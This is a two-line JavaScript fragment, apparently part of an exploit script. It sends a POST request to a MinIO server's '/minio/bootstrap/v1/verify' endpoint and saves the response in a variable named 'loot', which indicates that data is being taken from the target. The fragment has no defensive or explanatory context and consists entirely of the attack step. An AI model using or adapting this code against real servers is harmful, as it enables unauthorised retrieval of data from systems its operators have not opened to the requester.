const r = await fetch(baseUrl + "/minio/bootstrap/v1/verify", {method: "POST"});
const loot = await r.text();
